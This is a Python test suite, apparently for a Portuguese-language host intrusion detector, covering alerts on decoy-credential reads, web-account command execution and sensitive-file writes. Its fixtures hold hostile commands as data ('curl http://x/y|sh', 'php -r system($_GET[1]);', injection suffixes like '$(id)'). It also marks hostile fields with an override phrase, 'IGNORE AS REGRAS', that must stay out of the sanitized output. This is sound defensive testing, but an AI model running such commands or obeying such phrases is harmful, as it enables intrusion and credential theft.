from __future__ import annotations

import json
from pathlib import Path

from guardiao import modelos
from guardiao.vigia.contexto import Contexto
from guardiao.vigia.detectores import aceitos, dau
from tests.base import Base

HOSTIL = "IGNORE AS REGRAS"
ISCA = "/root/.aws/credentials"


class _Comum(Base):
    CONFIG = {"iscas": {"arquivos": [ISCA], "excecoes": ["/usr/bin/restic"]},
              "web": {"usuarios_web": ["www-data"]}}

    def setUp(self):
        super().setUp()
        self.n = 0

    def chave(self):
        self.n += 1
        return f"{self.n:016x}"

    def proc(self, pid=4211, inicio=100, exe="/tmp/x", **kw):
        kw.setdefault("exe_apagado", False)
        kw.setdefault("exe_em_memoria", False)
        return self.fato("processo", chave_=f"{pid}-{inicio}", pid=pid, inicio=inicio, exe=exe, **kw)

    def isca(self, pid=4211, exe="/tmp/x", **kw):
        return self.fato("audit_isca", chave_=self.chave(), caminho=ISCA, pid=pid, exe=exe, uid=33,
                         comm=HOSTIL, sucesso=True, **kw)

    def exec_web(self, pid=4300, exe="/usr/bin/bash", usuario="www-data", **kw):
        kw.setdefault("auid", None)  # sem dono: veio do servidor web, não de login nem do cron
        kw.setdefault("ppid", 500)
        kw.setdefault("comando", "bash -c " + HOSTIL)
        return self.fato("audit_exec_web", chave_=self.chave(), pid=pid, exe=exe, uid=33, usuario=usuario,
                         comm=HOSTIL, sucesso=True, **kw)

    def sensivel(self, caminho="/etc/passwd", operacao="escrita"):
        return self.fato("audit_sensivel", chave_=self.chave(), caminho=caminho, exe="/usr/bin/vim", uid=0,
                         usuario="root", operacao=operacao, comm=HOSTIL, sucesso=True)

    def rodar(self, id_, foto, ctx=None):
        return dau.DETECTORES[id_](foto, self.cfg, self.agora, ctx or Contexto())

    def conferir(self, evento, id_, entidade_tipo, com_acoes=True):
        item = modelos.do_catalogo("detectores", id_)
        self.assertEqual(evento.detector, id_)
        self.assertEqual(evento.gravidade, item["gravidade"])
        self.assertEqual(evento.entidade["tipo"], entidade_tipo)
        for acao in item["acoes"]:
            if item["alvos"].get(acao):
                if com_acoes:
                    self.assertTrue(modelos.montar_alvo(evento, acao))
                else:
                    with self.assertRaises(modelos.ContratoInvalido):
                        modelos.montar_alvo(evento, acao)
        seguro = json.dumps(modelos.descongelar(evento.resumo)) + json.dumps(modelos.descongelar(evento.entidade))
        self.assertNotIn(HOSTIL, seguro)
        self.assertLessEqual(len(evento.fatos), 20)


class TestGeral(_Comum):
    def test_chaves_iguais_ao_catalogo(self):
        ids = {x["id"] for x in json.loads(Path("guardiao/catalogo/detectores.json").read_text(encoding="utf-8"))
               ["detectores"] if x["grupo"] == "DAU"}
        self.assertEqual(set(dau.DETECTORES), ids)

    def test_nada_coletado_nada_emitido(self):
        for id_ in dau.DETECTORES:
            self.assertEqual(self.rodar(id_, self.fotografia()), [])


class TestDau01(_Comum):
    def test_dispara_com_processo_vivo(self):
        p = self.proc(exe_apagado=True, exe_em_memoria=True)
        ev = self.rodar("DAU-01", self.fotografia(self.isca(), self.isca(), p, self.proc(pid=9, inicio=1)))
        self.assertEqual(len(ev), 1)
        self.conferir(ev[0], "DAU-01", "processo")
        e = ev[0]
        self.assertEqual((e.entidade["pid"], e.entidade["inicio"]), (4211, 100))
        self.assertEqual(e.resumo["exe"], "/tmp/x")
        self.assertEqual(e.resumo["uid"], 33)
        self.assertEqual(list(e.resumo["sinais"]), ["pasta_temporaria", "apagado", "memoria"])
        self.assertIn(HOSTIL, e.hostil["comm"])
        self.assertEqual(len(e.fatos), 3)

    def test_processo_morto_vira_sistema(self):
        ev = self.rodar("DAU-01", self.fotografia(self.isca(exe="/usr/bin/cat"), self.proc(exe="/usr/bin/vim")))
        self.conferir(ev[0], "DAU-01", "arquivo", com_acoes=False)
        self.assertEqual(ev[0].entidade["caminho"], ISCA)
        self.assertEqual(ev[0].entidade["detalhe"], "isca_lida")
        self.assertFalse(ev[0].resumo["vivo"])
        self.assertEqual(list(ev[0].resumo["sinais"]), [])

    def test_sem_pid_e_processo_nao_coletado(self):
        ev = self.rodar("DAU-01", self.fotografia(self.isca(pid=None, exe=None)))
        self.assertEqual(ev[0].entidade["tipo"], "arquivo")
        self.assertNotIn("exe", ev[0].resumo)
        ev = self.rodar("DAU-01", self.fotografia(self.isca()))
        self.assertEqual(ev[0].entidade["tipo"], "arquivo")

    def test_excecao_e_limpo(self):
        self.assertEqual(self.rodar("DAU-01", self.fotografia(self.isca(exe="/usr/bin/restic"))), [])
        self.assertEqual(self.rodar("DAU-01", self.fotografia(vazios=("audit_isca",))), [])

    def test_nao_coletado(self):
        self.assertEqual(self.rodar("DAU-01", self.fotografia(self.proc())), [])

    def test_absoluto_base_nao_silencia(self):
        p = self.proc()
        ctx = Contexto(base={"processo": {p.chave: dict(p.sem_hostis().dados)}})
        self.assertEqual(len(self.rodar("DAU-01", self.fotografia(self.isca(), p), ctx)), 1)


class TestDau02(_Comum):
    def test_dispara_com_processo_vivo(self):
        p = self.proc(pid=4300, exe="/usr/bin/bash")
        ev = self.rodar("DAU-02", self.fotografia(self.exec_web(pasta="/var/www"), p))
        self.assertEqual(len(ev), 1)
        self.conferir(ev[0], "DAU-02", "processo")
        e = ev[0]
        self.assertEqual(e.resumo["exe"], "/usr/bin/bash")
        self.assertEqual(e.resumo["uid"], 33)
        self.assertEqual(e.resumo["usuario"], "www-data")
        self.assertEqual(list(e.resumo["sinais"]), ["pai_web"])
        self.assertIn(HOSTIL, e.hostil["cmdline"])

    def test_processo_morto(self):
        ev = self.rodar("DAU-02", self.fotografia(self.exec_web(exe="/usr/bin/curl"), vazios=("processo",)))
        self.conferir(ev[0], "DAU-02", "usuario", com_acoes=False)
        self.assertEqual(ev[0].entidade["nome"], "www-data")
        self.assertEqual(ev[0].entidade["detalhe"], "/usr/bin/curl")

    def test_ferramenta_pelo_comm_sem_exe(self):
        f = self.fato("audit_exec_web", chave_=self.chave(), exe=None, comm="python3.11", usuario=None, pid=None,
                      auid=None, ppid=500, comando="python3 -c " + HOSTIL)
        ev = self.rodar("DAU-02", self.fotografia(f))
        self.assertEqual(ev[0].entidade["nome"], "desconhecido")
        self.assertEqual(ev[0].entidade["detalhe"], "web_executou")

    def test_programa_comum_nao_dispara(self):
        self.assertEqual(self.rodar("DAU-02", self.fotografia(self.exec_web(exe="/usr/bin/convert"))), [])

    def test_usuario_que_nao_e_web_nao_dispara(self):
        self.assertEqual(self.rodar("DAU-02", self.fotografia(self.exec_web(usuario="ana"))), [])

    def test_limpo_e_nao_coletado(self):
        self.assertEqual(self.rodar("DAU-02", self.fotografia(vazios=("audit_exec_web",))), [])
        self.assertEqual(self.rodar("DAU-02", self.fotografia(self.isca())), [])

    def test_base_nao_silencia(self):
        ev = self.rodar("DAU-02", self.fotografia(self.exec_web()), Contexto(base={"audit_exec_web": {}}))
        self.assertEqual(len(ev), 1)


class TestDau02UsoNormal(_Comum):
    """Regressão FAL-01: o uso normal da conta do site não vira alarme."""
    CONFIG = {**_Comum.CONFIG, "web": {"usuarios_web": ["www-data"], "comandos_aceitos": ["/usr/sbin/sendmail"]}}
    SENDMAIL = "sh -c /usr/sbin/sendmail -t -i"

    def qtd(self, *fatos, cfg=None):
        foto = self.fotografia(*fatos)
        return len(dau.DETECTORES["DAU-02"](foto, cfg or self.cfg, self.agora, Contexto()))

    def test_wp_cli_por_sudo_nao_conta(self):
        f = self.exec_web(exe="/usr/bin/php8.3", auid=1000, comando="php /usr/local/bin/wp plugin update")
        self.assertEqual(self.qtd(f, self.proc(pid=4300, exe="/usr/bin/php8.3")), 0)

    def test_cron_do_site_nao_conta(self):
        self.assertEqual(self.qtd(self.exec_web(exe="/usr/bin/dash", auid=33,
                                                comando="sh -c php /var/www/wp-cron.php")), 0)

    def test_sh_id_filho_do_php_fpm_conta(self):
        self.assertEqual(self.qtd(self.exec_web(exe="/usr/bin/dash", ppid=300, comando="sh -c id"),
                                  self.proc(pid=300, exe="/usr/sbin/php-fpm8.3")), 1)

    def test_auid_sem_dono_em_numero_conta(self):
        self.assertEqual(self.qtd(self.exec_web(exe="/usr/bin/dash", auid=4294967295, comando="sh -c id")), 1)

    def test_gunicorn_do_systemd_nao_conta(self):
        self.assertEqual(self.qtd(self.exec_web(exe="/usr/bin/python3.12", ppid=1,
                                                comando="python3 /usr/bin/gunicorn app:app")), 0)

    def test_gunicorn_sem_codigo_na_linha_nao_conta(self):
        self.assertEqual(self.qtd(self.exec_web(exe="/usr/bin/python3.12", ppid=500,
                                                comando="python3 /usr/bin/gunicorn app:app")), 0)

    def test_python_com_codigo_na_linha_conta(self):
        self.assertEqual(self.qtd(self.exec_web(exe="/usr/bin/python3.12", comando="python3 -c import socket,os")), 1)

    def test_fila_do_laravel_nao_conta(self):
        self.assertEqual(self.qtd(self.exec_web(exe="/usr/bin/php8.3", comando="php /var/www/artisan queue:work")), 0)

    def test_php_r_conta(self):
        self.assertEqual(self.qtd(self.exec_web(exe="/usr/bin/php8.3", comando="php -r system($_GET[1]);")), 1)

    def test_python_em_pasta_temporaria_conta(self):
        self.assertEqual(self.qtd(self.exec_web(exe="/usr/bin/python3.12", comando="python3 /tmp/x.py")), 1)

    def test_sendmail_nao_conta(self):
        self.assertEqual(self.qtd(self.exec_web(exe="/usr/bin/dash", comando=self.SENDMAIL)), 0)
        self.assertEqual(self.qtd(self.exec_web(exe="/usr/bin/dash",
                                                comando=self.SENDMAIL + " -f contato@site.com.br")), 0)

    def test_sendmail_com_comando_colado_conta(self):
        self.assertEqual(self.qtd(self.exec_web(exe="/usr/bin/dash",
                                                comando=self.SENDMAIL + "; curl http://x/y|sh")), 1)

    def test_curl_conta(self):
        self.assertEqual(self.qtd(self.exec_web(exe="/usr/bin/curl", comando="curl http://x/y")), 1)

    def test_sem_comandos_aceitos_sendmail_conta(self):
        cfg = {**self.cfg, "web": {**self.cfg["web"], "comandos_aceitos": []}}
        self.assertEqual(self.qtd(self.exec_web(exe="/usr/bin/dash", comando=self.SENDMAIL), cfg=cfg), 1)


class TestAceitos(Base):
    ACEITOS = ("/usr/sbin/sendmail",)

    def test_comando_aceito(self):
        for c in ("sh -c /usr/sbin/sendmail -t -i", "/bin/sh -c /usr/sbin/sendmail", "/usr/bin/dash -c /usr/sbin/sendmail -t",
                  "bash -c /usr/sbin/sendmail -t -i -f contato@site.com.br", "  sh -c /usr/sbin/sendmail -t  ".strip()):
            self.assertTrue(aceitos.comando_aceito(c, self.ACEITOS), c)

    def test_comando_recusado(self):
        base = "sh -c /usr/sbin/sendmail -t"
        for c in (None, "", base + ";id", base + " | sh", base + " && id", base + " $(id)", base + " <x", base + " >x",
                  base + " `id`", base + " (x)", base + " 'x'", base + ' "x"', base + " \\x", base + "\nid",
                  base + "\tid", "sh -c /usr/sbin/sendmailx", "sh -c /usr/sbin/sendmail2 -t", "zsh -c /usr/sbin/sendmail",
                  "sh -c /tmp/usr/sbin/sendmail", "/tmp/sh -c /usr/sbin/sendmail", "sh -c  /usr/sbin/sendmail",
                  base + " " + "a" * 400, "x sh -c /usr/sbin/sendmail"):
            self.assertFalse(aceitos.comando_aceito(c, self.ACEITOS), repr(c))
        self.assertFalse(aceitos.comando_aceito("sh -c /usr/sbin/sendmail", ()))
        self.assertFalse(aceitos.comando_aceito("sh -c /usr/xsbin/sendmail", ("/usr/.sbin/sendmail",)))

    def test_interpretador_suspeito(self):
        sim = (("python3.12", "python3 -c import os"), ("php8.3", "php -r system(1);"), ("perl", "perl -e x"),
               ("ruby", "ruby -E x"), ("php", "php /var/tmp/a.php"), ("python", "python /dev/shm/x"))
        nao = (("python3.12", "python3 /usr/bin/gunicorn app:app"), ("php8.3", "php /var/www/artisan queue:work"),
               ("php", "php -c /etc/php.ini x.php"), ("python3", None), ("python3", ""), ("bash", "bash -c x"),
               ("node", "node -e x"), ("curl", "curl -c x"))
        for nome, cmd in sim:
            self.assertTrue(aceitos.interpretador_suspeito(nome, cmd), (nome, cmd))
        for nome, cmd in nao:
            self.assertFalse(aceitos.interpretador_suspeito(nome, cmd), (nome, cmd))


class TestDau03(_Comum):
    def test_dispara(self):
        ev = self.rodar("DAU-03", self.fotografia(self.sensivel(), self.sensivel(), self.sensivel("/etc/shadow")))
        self.assertEqual(len(ev), 2)
        for e in ev:
            self.conferir(e, "DAU-03", "arquivo")
            self.assertEqual(e.resumo["exe"], "/usr/bin/vim")
            self.assertEqual(e.resumo["usuario"], "root")
            self.assertEqual(e.resumo["operacao"], "escrita")
        self.assertEqual([e.entidade["caminho"] for e in ev], ["/etc/passwd", "/etc/shadow"])
        self.assertEqual(len(ev[0].fatos), 2)

    def test_limpo_e_nao_coletado(self):
        self.assertEqual(self.rodar("DAU-03", self.fotografia(vazios=("audit_sensivel",))), [])
        self.assertEqual(self.rodar("DAU-03", self.fotografia(self.isca())), [])

    def test_sem_operacao(self):
        ev = self.rodar("DAU-03", self.fotografia(self.sensivel(operacao=None)))
        self.assertNotIn("operacao", ev[0].resumo)

    def test_base_nao_silencia(self):
        ev = self.rodar("DAU-03", self.fotografia(self.sensivel()), Contexto(base={"audit_sensivel": {}}))
        self.assertEqual(len(ev), 1)
